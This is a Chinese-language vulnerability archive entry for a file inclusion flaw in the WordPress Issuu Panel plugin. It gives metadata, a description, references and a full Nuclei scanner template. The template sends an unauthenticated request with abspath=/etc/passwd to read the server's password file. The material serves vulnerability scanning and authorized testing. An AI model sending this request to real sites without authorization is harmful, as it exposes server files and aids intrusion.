---
title: 'issuu-panel-lfi: Wordpress Plugin Issuu Panel Remote/Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: Issuu Panel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/issuu-panel-lfi.yaml
biupoc_url: https://poc.biu.life/ti/b18iR2ARrUe_ykogglzXszpR6FCeUcCQm_ymqguHSRcvtuzoA6AwOGB6KYvkNQD8q-qCbf6rbcBIPOtnomefyrhXz7MT-QQFhI6LMTssV701bt34KBDDFyB9VAP9
references:
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-issuu-panel-local-remote-file-inclusion-1-6
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-issuu-panel-local-remote-file-inclusion-1-6/
- https://cxsecurity.com/issue/WLB-2016030131
- https://gist.github.com/CCrashBandicot
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.6
---

# issuu-panel-lfi: Wordpress Plugin Issuu Panel Remote/Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/b18iR2ARrUe_ykogglzXszpR6FCeUcCQm_ymqguHSRcvtuzoA6AwOGB6KYvkNQD8q-qCbf6rbcBIPOtnomefyrhXz7MT-QQFhI6LMTssV701bt34KBDDFyB9VAP9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Issuu Panel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The WordPress Issuu Plugin includes an arbitrary file disclosure vulnerability that allows unauthenticated attackers to disclose the content of local and remote files.

## PoC

```yaml
id: issuu-panel-lfi

info:
  name: Wordpress Plugin Issuu Panel Remote/Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: The WordPress Issuu Plugin includes an arbitrary file disclosure vulnerability that allows unauthenticated attackers to disclose the content of local and remote files.
  reference:
    - https://cxsecurity.com/issue/WLB-2016030131
    - https://wordpress.org/plugins/issuu-panel/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: wp-plugin,wordpress,lfi,rfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/issuu-panel/menu/documento/requests/ajax-docs.php?abspath=%2Fetc%2Fpasswd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207464119a8f17a8c293416fb6b97ff82b3a1de2aac83aa0710d64cf4edef75c14022100925ef5f5b9441eb9df4e464cdbffa431b9ac19695cba1048c684b09d083578d2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_issuu-panel-lfi-wordpress-plugin-issuu-panel-remote-local-file-inclusion.yaml`](../../pocs/2025/2025_issuu-panel-lfi-wordpress-plugin-issuu-panel-remote-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/issuu-panel-lfi.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-issuu-panel-local-remote-file-inclusion-1-6
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-issuu-panel-local-remote-file-inclusion-1-6/
- https://cxsecurity.com/issue/WLB-2016030131
- https://gist.github.com/CCrashBandicot
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.6
